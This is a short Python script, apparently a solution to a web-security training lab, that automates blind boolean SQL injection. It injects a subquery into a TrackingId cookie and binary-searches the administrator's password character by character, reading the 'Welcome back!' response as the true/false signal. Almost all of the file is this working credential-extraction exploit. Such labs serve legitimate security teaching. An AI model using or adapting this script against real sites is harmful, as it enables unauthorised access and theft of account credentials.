import requests



# INPUTS: from .env; or you can just set them directly here
import os
from dotenv import load_dotenv
load_dotenv()
url = os.getenv("URL")
init_tracking_id = os.getenv("TRACKING_ID")



# LOGICS

# get letters to be tested
alphabet = ['a']
for i in range(25):
    alphabet.append(chr(ord(alphabet[i])+1))
numbers = ['0', '1', '2', '3', '4', '5', '6', '7', '8', '9']
test_letters_list = numbers + alphabet # IMPORTANT: numbers come before letters in ASCII. This affects the SQL query response

# set headers (they won't change)
headers = {
    "Host": f"{url[8:]}",
    "Referer": f"{url}/login",
}

ans = []

for k in range(20):
    left_idx = 0
    right_idx = len(test_letters_list) - 1
    while left_idx <= right_idx:
        letter_idx = (left_idx + right_idx)//2

        letter = test_letters_list[letter_idx]
        
        print(f"Testing if < {letter}...")

        cookies = {
            "TrackingId": f"{init_tracking_id}' AND (SELECT SUBSTRING(password,{k+1},1) FROM users WHERE username='administrator')<'{letter}", # injected statement
        }

        response = requests.get(
            url,
            headers=headers,
            cookies=cookies
        )

        if "Welcome back!" in response.text: # CONDITION: you know "Welcome back!" will appear in the site if the injected statement is true
            right_idx = letter_idx - 1
        else:
            print(f"Testing if = {letter}...")
            cookies = {
                "TrackingId": f"{init_tracking_id}' AND (SELECT SUBSTRING(password,{k+1},1) FROM users WHERE username='administrator')='{letter}", # injected statement
            }

            response = requests.get(
                url,
                headers=headers,
                cookies=cookies
            )
            if "Welcome back!" in response.text: # CONDITION: you know "Welcome back!" will appear in the site if the injected statement is true
                print(f"Found letter in position {k+1}!")
                ans.append(letter)
                break
            else:
                left_idx = letter_idx + 1
            
print("".join(ans))